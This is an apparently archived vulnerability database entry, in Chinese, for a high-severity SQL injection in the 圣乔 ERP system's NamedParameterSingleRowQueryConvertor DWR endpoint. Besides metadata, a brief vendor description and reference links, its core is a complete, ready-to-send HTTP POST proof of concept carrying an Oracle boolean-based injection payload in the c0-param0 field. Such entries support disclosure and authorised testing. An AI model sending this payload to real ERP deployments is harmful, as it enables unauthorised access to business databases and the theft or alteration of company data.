---
title: 圣乔ERP系统 NamedParameterSingleRowQueryConvertor 接口存在SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: ''
product: 圣乔ERP系统
published: '2024-11-29'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2024-8526.html
biupoc_url: https://poc.biu.life/ti/RUCBzD9VgLHUH1kDsf5p_dXcYECuTZ3EdV9d8LSyydK5g41yH08VXOzuw0J6ShLIFjggHfw9pCCVRy6pnVMhld0Q7blzvcMXzqJqeXX1sXorlR38xr5aO2nAeap58gJY-nu9ByJC0-qyyN55
references:
- https://github.com/Sec-Fork/POC-20250106/blob/main/%E5%9C%A3%E4%B9%94ERP/%E5%9C%A3%E4%B9%94ERP%E7%B3%BB%E7%BB%9FSingleRowQueryConvertor%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://ddpoc.com/DVB-2024-8526.html
- https://www.h3c.com/cn/d_202502/2352259_30003_0.htm
- https://www.vulncheck.com/advisories/st-joes-erp-system-sqli
- https://cn-sec.com/archives/3550682.html
- https://cn-sec.com/archives/3589990.html
- https://ddpoc.com/DVB-2024-8568.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E5%9C%A3%E4%B9%94ERP/%E5%9C%A3%E4%B9%94ERP%E7%B3%BB%E7%BB%9FSingleRowQueryConvertor%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
---

# 圣乔ERP系统 NamedParameterSingleRowQueryConvertor 接口存在SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/RUCBzD9VgLHUH1kDsf5p_dXcYECuTZ3EdV9d8LSyydK5g41yH08VXOzuw0J6ShLIFjggHfw9pCCVRy6pnVMhld0Q7blzvcMXzqJqeXX1sXorlR38xr5aO2nAeap58gJY-nu9ByJC0-qyyN55) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：圣乔ERP系统
- **收录日期**：2024-11-29
- **PoC 状态**：Public

## 描述

杭州圣乔科技有限公司成立于2007年02月27日，注册地位于浙江省杭州市拱墅区和睦路555号201幢116室，法定代表人为张鹏。经营范围包括计算机软硬件、电子产品的技术开发、销售。该公司开发的圣乔ERP系统存在SQL注入漏洞

## PoC

```http
POST /erp/dwr/call/plaincall/NamedParameterSingleRowQueryConvertor.queryForString.dwr HTTP/1.1
Host: 
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36
Accept: */*
Accept-Encoding: gzip, deflate
Accept-Language: zh-CN,zh;q=0.9
Content-Type: application/x-www-form-urlencoded; charset=utf-8
Connection: close
 
c0-id=0
batchId=0
callCount=1
c0-param1=Object_Object:{}
page=/erp/dwr/test/NamedParameterSingleRowQueryConvertor
httpSessionId=47CA299619667847F1BB450454E6C2D4
scriptSessionId=F3F037EB7A5102043AD4CEB47EB17A7275
c0-scriptName=NamedParameterSingleRowQueryConvertor
c0-methodName=queryForString
c0-param0=(SELECT UPPER(XMLType(CHR(60)||CHR(58)||CHR(113)||CHR(106)||CHR(122)||CHR(122)||CHR(113)||(SELECT (CASE WHEN (99=99) THEN 1 ELSE 0 END) FROM DUAL)||CHR(113)||CHR(118)||CHR(122)||CHR(118)||CHR(113)||CHR(62))) FROM DUAL)
```

独立文件：[`pocs/2024/2024_圣乔erp系统-namedparametersinglerowqueryconvertor-接口存在sql注入漏洞.http`](../../pocs/2024/2024_圣乔erp系统-namedparametersinglerowqueryconvertor-接口存在sql注入漏洞.http)


## 参考链接

- 来源：https://www.ddpoc.com/DVB-2024-8526.html
- https://github.com/Sec-Fork/POC-20250106/blob/main/%E5%9C%A3%E4%B9%94ERP/%E5%9C%A3%E4%B9%94ERP%E7%B3%BB%E7%BB%9FSingleRowQueryConvertor%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://ddpoc.com/DVB-2024-8526.html
- https://www.h3c.com/cn/d_202502/2352259_30003_0.htm
- https://www.vulncheck.com/advisories/st-joes-erp-system-sqli
- https://cn-sec.com/archives/3550682.html
- https://cn-sec.com/archives/3589990.html
- https://ddpoc.com/DVB-2024-8568.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E5%9C%A3%E4%B9%94ERP/%E5%9C%A3%E4%B9%94ERP%E7%B3%BB%E7%BB%9FSingleRowQueryConvertor%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
